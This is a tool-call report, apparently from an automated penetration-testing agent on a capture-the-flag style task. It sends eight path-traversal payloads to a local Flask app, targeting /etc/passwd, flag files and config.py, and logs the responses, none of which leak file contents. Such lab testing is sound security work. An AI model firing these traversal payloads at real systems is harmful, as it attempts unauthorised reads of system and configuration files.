# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-6-3
- **Identifier**: cmdi_and_lfi_path_test
- **Call ID**: 3JTpljR8l17XdfaJdhDAOXWXNxP

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:5003
concurrent: 8
delay-seconds: 0
https: auto
max-body-size: 2048
method: GET
paths: |-
    /page?file=../../etc/passwd
    /static/../flag.txt
    /uploads/../flag
    /../config.py
    /%2e%2e/config.py
    /employee/login?file=../../etc/passwd
    /admin/login?file=../../etc/passwd
    /../../etc/passwd
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 8
[info] Concurrency: 8, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/8] /page?file=../../etc/passwd -> Status: 404, Size: 207 bytes
[info] [3/8] /uploads/../flag -> Status: 404, Size: 207 bytes
[info] [8/8] /../../etc/passwd -> Status: 404, Size: 207 bytes
[info] [6/8] /employee/login?file=../../etc/passwd -> Status: 200, Size: 3034 bytes
[info] [2/8] /static/../flag.txt -> Status: 404, Size: 207 bytes
[info] [7/8] /admin/login?file=../../etc/passwd -> Status: 200, Size: 3028 bytes
[info] [5/8] /%2e%2e/config.py -> Status: 404, Size: 207 bytes
[info] [4/8] /../config.py -> Status: 404, Size: 207 bytes
[info] === Batch Request Summary ===
[info] Total: 8, Success: 8, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-4096577343.txt
[info] === Batch HTTP Request Results ===
Total Requests: 8
Successful: 8
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /page?file=../../etc/passwd
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 01:31:06 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #3 ---
Path: /uploads/../flag
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 01:31:06 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #8 ---
Path: /../../etc/passwd
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 01:31:06 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #6 ---
Path: /employee/login?file=../../etc/passwd
Status: 200
Size: 3034 bytes
HTTPS: false
Response (truncated to 2048 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 01:31:06 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 3034

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Login</title>
    <link href="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <div class="container">
        <div class="row justify-content-center mt-5">
            <div class="col-md-6">
                <div class="card">
                    <div class="card-header text-center">
                        <h4>Login</h4>
                    </div>
                    <div class="card-body">
                        
                            
                        
                        <form method="post" >
                            <input type="hidden" name="role" value="employee"> 
                            <div class="form-group">
                                <label for="username">Username</label>
                                <input type="text" class="form-control" id="username" name="username" required>
                            </div>
                            <div class="form-group">
                                <label for="password">Password</label>
                                <input type="password" class="form-control" id="password" name="password" required>
                            </div>
                            <button type="submit" class="btn btn-primary btn-block">Login</button>
                        </form>
                    </div>
                </div>
            </div>
        </div>
    </div>

    <script src="https://ajax.googleapis.com/ajax/libs/jquery/3.5.1/jquery.min.js"></script>
    <script src="https://cdnjs.cloudflare.com/ajax/libs/popper.js/1.16.0/umd/popper.min.js"></script>
    <script src="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/js/bootstrap.min.js"></scrip
... (truncated)

--- Request #2 ---
Path: /static/../flag.txt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 01:31:06 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #7 ---
Path: /admin/login?file=../../etc/passwd
Status: 200
Size: 3028 bytes
HTTPS: false
Response (truncated to 2048 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 01:31:06 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 3028

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Login</title>
    <link href="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <div class="container">
        <div class="row justify-content-center mt-5">
            <div class="col-md-6">
                <div class="card">
                    <div class="card-header text-center">
                        <h4>Login</h4>
                    </div>
                    <div class="card-body">
                        
                            
                        
                        <form method="post" >
                            <input type="hidden" name="role" value="admin"> 
                            <div class="form-group">
                                <label for="username">Username</label>
                                <input type="text" class="form-control" id="username" name="username" required>
                            </div>
                            <div class="form-group">
                                <label for="password">Password</label>
                                <input type="password" class="form-control" id="password" name="password" required>
                            </div>
                            <button type="submit" class="btn btn-primary btn-block">Login</button>
                        </form>
                    </div>
                </div>
            </div>
        </div>
    </div>

    <script src="https://ajax.googleapis.com/ajax/libs/jquery/3.5.1/jquery.min.js"></script>
    <script src="https://cdnjs.cloudflare.com/ajax/libs/popper.js/1.16.0/umd/popper.min.js"></script>
    <script src="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/js/bootstrap.min.js"></script>

... (truncated)

--- Request #5 ---
Path: /%2e%2e/config.py
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 01:31:06 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #4 ---
Path: /../config.py
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 01:31:06 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /page?file=../../etc/passwd                        404      207       
[info] 3      /uploads/../flag                                   404      207       
[info] 8      /../../etc/passwd                                  404      207       
[info] 6      /employee/login?file=../../etc/passwd              200      3034      
[info] 2      /static/../flag.txt                                404      207       
[info] 7      /admin/login?file=../../etc/passwd                 200      3028      
[info] 5      /%2e%2e/config.py                                  404      207       
[info] 4      /../config.py                                      404      207       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
